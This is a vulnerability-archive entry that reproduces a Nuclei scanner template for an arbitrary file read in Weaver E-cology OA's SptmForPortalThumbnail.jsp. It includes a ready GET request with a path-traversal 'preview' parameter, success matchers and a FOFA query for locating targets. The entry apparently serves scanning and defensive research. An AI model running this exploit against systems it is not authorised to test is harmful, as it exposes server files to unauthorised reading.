---
title: 'weaver-sptmforportalthumbnail-lfi: OA E-Weaver SptmForPortalThumbnail - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: E-Weaver SptmForPortalThumbnail
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-sptmforportalthumbnail-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Ds5xVsHWFCMt9YLV2RMOycB1Tq4CDzBFAdYNvXse7WHGnohmuTUrfXC7fVcg23gqaJ23hCpMscluFC43DeJGJspumA5oj5omJGVh4jec3GCZuuHNhSW9i0avHsmRq7TM1AaKZuUz
references:
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-cology8-SptmForPortalThumbnail.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/poc/DVB-2022-3792.html
- https://github.com/myh0st/scripts/blob/master/weaver-sptmforportalthumbnail-lfi.py
- https://cn-sec.com/archives/tag/sptmforportalthumbnail
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/SleepingBag945/dddd
- https://mygit.osfipin.com/release/121573780
- https://github.com/zan8in/wy876-POC
- https://gitee.com/hxyue/POC1
---

# weaver-sptmforportalthumbnail-lfi: OA E-Weaver SptmForPortalThumbnail - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ds5xVsHWFCMt9YLV2RMOycB1Tq4CDzBFAdYNvXse7WHGnohmuTUrfXC7fVcg23gqaJ23hCpMscluFC43DeJGJspumA5oj5omJGVh4jec3GCZuuHNhSW9i0avHsmRq7TM1AaKZuUz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：E-Weaver SptmForPortalThumbnail
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The controllable preview parameters of SptmForPortalThumbnail.jsp are not filtered and are directly spliced to the web root directory for file downloading.

## PoC

```yaml
id: weaver-sptmforportalthumbnail-lfi

info:
  name: OA E-Weaver SptmForPortalThumbnail - Arbitrary File Read
  author: SleepingBag945
  severity: high
  description: |
    The controllable preview parameters of SptmForPortalThumbnail.jsp are not filtered and are directly spliced to the web root directory for file downloading.
  reference:
    - http://124.223.89.192/archives/e-cology8-14
    - https://github.com/GREENHAT7/pxplan/blob/main/xray_pocs/yaml-poc-weaver-weaver_e_cology_oa-readfile-CT-479157.yml
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: true
    max-request: 1
    vendor: weaver
    product: e-cology
    fofa-query: app="泛微-E-Weaver"
  tags: weaver,e-cology,oa,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/portal/SptmForPortalThumbnail.jsp?preview=portal/SptmForPortalThumbnail.jsp"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "weaver.general.BaseBean"
          - "getServletConfig"
        condition: and

      - type: word
        part: header
        words:
          - "image/png"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100efa47ceb51790c25fa5e7e06c3a04fa3ac178451420b59fdfefbbe6ad8239a250221009f6e842f98d62ff26f2ff1db66f3fbdb96ac376f1a40cbde39cb9dc455509e0c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-sptmforportalthumbnail-lfi-oa-e-weaver-sptmforportalthumbnail-arbitrary-file-read.yaml`](../../pocs/2025/2025_weaver-sptmforportalthumbnail-lfi-oa-e-weaver-sptmforportalthumbnail-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-sptmforportalthumbnail-lfi.yaml
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-cology8-SptmForPortalThumbnail.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/poc/DVB-2022-3792.html
- https://github.com/myh0st/scripts/blob/master/weaver-sptmforportalthumbnail-lfi.py
- https://cn-sec.com/archives/tag/sptmforportalthumbnail
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/SleepingBag945/dddd
- https://mygit.osfipin.com/release/121573780
- https://github.com/zan8in/wy876-POC
- https://gitee.com/hxyue/POC1
